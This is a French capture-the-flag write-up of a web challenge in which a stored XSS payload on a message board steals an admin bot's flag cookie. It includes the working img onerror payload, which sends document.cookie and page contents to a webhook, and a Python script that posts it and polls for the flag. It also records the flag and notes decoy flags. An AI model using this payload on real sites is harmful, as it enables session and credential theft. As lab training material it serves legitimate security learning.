# Le tableau du Griot

- Catégorie : web
- Points : 150

## L'énoncé

Board de messages où un bot admin « Griot » visite régulièrement la page. Le but est d'exfiltrer son cookie de flag via une XSS stockée, en utilisant le webhook `/webhook?data=...` fourni.

## Ce que j'ai fait

1. Poster un message contenant un `<img src=x onerror=...>` court (le champ est limité à 1000 caractères) qui envoie `document.cookie` vers `/webhook?data=X:`.
2. Lire `/webhook/view` : une ligne du bot apparaît avec deux cookies — `silyctf_flag` (réel) et `silyctf_flag_bak` (leurre).
3. Soumettre uniquement la valeur de `silyctf_flag`, pas le cookie backup ni le faux flag du commentaire HTML.

## Ce que j'ai tapé

```bash
$ python3 - <<'PY'
import requests
 base = open('/home/Katagiri/arpt-ctf-challenge/4/base.txt').read().strip()
payload = """<img src=x onerror="let s=document.cookie+'|'+JSON.stringify([localStorage.length,sessionStorage.length])+'|'+location.href+'|'+document.referrer+'|'+document.documentElement.innerHTML.slice(0,1200);new Image().src='/webhook?data=X:'+encodeURIComponent(s)">"""
r = requests.post(base+'/board', data={'author':'kev','content':payload}, timeout=10, allow_redirects=False)
print('post', r.status_code, 'len', len(payload))
PY
post 302 len 257

$ curl -s "$base/webhook/view" | grep -o 'silyctf_flag=GN{[^}]*}' | cut -d= -f2
GN{f895d8317d20d5d2606f4b4377d25eea}
```

## Le script

```python
import re
import time

import requests
from bs4 import BeautifulSoup

 base = open('/home/Katagiri/arpt-ctf-challenge/4/base.txt').read().strip()

payload = """<img src=x onerror="let s=document.cookie+'|'+JSON.stringify([localStorage.length,sessionStorage.length])+'|'+location.href+'|'+document.referrer+'|'+document.documentElement.innerHTML.slice(0,1200);new Image().src='/webhook?data=X:'+encodeURIComponent(s)">"""

for _ in range(30):
    try:
        response = requests.get(base + '/board', timeout=5)
        if response.status_code == 200:
            break
    except requests.RequestException:
        pass
    time.sleep(2)

for attempt in range(6):
    posted = requests.post(
        base + '/board',
        data={'author': 'kev', 'content': payload},
        timeout=10,
        allow_redirects=False,
    )
    if posted.status_code == 302:
        break
    time.sleep(20)

for _ in range(900):
    try:
        html = requests.get(base + '/webhook/view', timeout=8).text
        soup = BeautifulSoup(html, 'html.parser')
        for tr in soup.select('table tr')[1:]:
            cells = [td.get_text(' ', strip=True) for td in tr.select('td')]
            if len(cells) != 3:
                continue
            match = re.search(r'silyctf_flag=(GN\{[^}]+\})', cells[2])
            if match:
                flag = match.group(1)
                print(flag)
                raise SystemExit
    except requests.RequestException:
        pass
    time.sleep(20)
```

## Fausses pistes

Le flag du commentaire HTML `<!-- [SYSTÈME] ... -->` est un leurre (testé deux fois, incorrect). Un payload long était tronqué à 1000 caractères au milieu du JS et ne s'exécutait pas. La surveillance filtrée sur une IP de bot attendue masquait les visites réelles : le bot est venu depuis une adresse locale, pas depuis l'IP historique. Le cookie `silyctf_flag_bak` est également un leurre.

## Ce que j'en retiens

Sur ce bot XSS avec webhook local, un payload court suffisait pour exfiltrer `document.cookie`. J'ai surveillé toutes les lignes du webhook sans filtrer sur l'IP : le bot est arrivé depuis localhost. J'ai aussi fait attention à ne pas confondre le cookie réel avec le `_bak` et à ne pas tenter le flag du commentaire « système ».


## Flag

```
GN{f895d8317d20d5d2606f4b4377d25eea}
```

---

Katagiri
